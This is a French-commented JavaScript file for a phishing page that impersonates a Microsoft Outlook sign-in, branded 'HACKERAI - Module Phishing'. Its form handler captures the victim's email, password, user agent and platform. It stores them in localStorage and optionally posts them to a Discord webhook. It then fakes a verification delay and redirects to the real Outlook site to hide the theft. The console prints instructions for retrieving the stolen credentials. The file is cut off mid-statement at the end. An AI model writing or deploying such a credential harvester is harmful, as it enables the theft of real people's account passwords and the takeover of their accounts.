// ========== CONFIGURATION ==========

// Méthode 1 : Discord webhook (optionnel)
const WEBHOOK_URL = '';  // Mets ton URL de webhook Discord ici

// Méthode 2 : Stockage local (sans serveur)
const STORAGE_KEY = '_msft_creds';

// URL de redirection après "succès"
const REDIRECT_URL = 'https://outlook.live.com';

// ========== FONCTIONS ==========

function captureCredentials(email, password) {
    const data = {
        email: email,
        password: password,
        timestamp: new Date().toISOString(),
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language
    };

    // Stockage local
    try {
        const existing = JSON.parse(localStorage.getItem(STORAGE_KEY) || '[]');
        existing.push(data);
        localStorage.setItem(STORAGE_KEY, JSON.stringify(existing));
    } catch(e) {
        console.error('Erreur de stockage:', e);
    }

    // Envoi webhook si configuré
    if (WEBHOOK_URL) {
        fetch(WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                content: '',
                embeds: [{
                    title: '🎯 Credentials capturés',
                    color: 0x0067b8,
                    fields: [
                        { name: 'Email', value: data.email, inline: true },
                        { name: 'Mot de passe', value: `||${data.password}||`, inline: true },
                        { name: 'Timestamp', value: data.timestamp, inline: false },
                        { name: 'User-Agent', value: data.userAgent.slice(0, 100), inline: false },
                        { name: 'Plateforme', value: data.platform, inline: true }
                    ]
                }]
            })
        }).catch(e => console.error('Webhook error:', e));
    }

    return data;
}

// Affiche les instructions dans la console
console.log('%c🔐 HACKERAI - Module Phishing', 'font-size:20px; font-weight:bold; color:#0067b8;');
console.log('%cPour récupérer les credentials stockés :', 'font-size:14px; color:#333;');
console.log(`console.table(JSON.parse(localStorage.getItem('${STORAGE_KEY}')))`);

// Gestion du submit du formulaire
document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const email = document.getElementById('email').value.trim();
    const password = document.getElementById('password').value;
    const errorMsg = document.getElementById('errorMsg');
    const submitBtn = document.getElementById('submitBtn');
    const loader = document.getElementById('loader');
    const successMsg = document.getElementById('successMsg');

    if (!email || !password) {
        errorMsg.textContent = 'Veuillez remplir tous les champs.';
        errorMsg.style.display = 'block';
        return;
    }

    // Cacher erreur, montrer loader
    errorMsg.style.display = 'none';
    submitBtn.style.display = 'none';
    loader.style.display = 'block';

    // Simuler un délai de vérification
    setTimeout(function() {
        // Capturer les credentials
        captureCredentials(email, password);

        // Cacher loader, montrer succès
        loader.style.display = 'none';
        successMsg.style.display = 'block';

        // Rediriger vers Outlook
        setTimeout(function() {
            if (REDIRECT_URL) {
                window.location.href = REDIRECT_URL;
            }
        }, 2500);
    }, 2000 + Math.random() * 1000);
});

// Empêcher la navigation des liens "Aide" et "Créer un compte"
document.querySelectorAll('.options
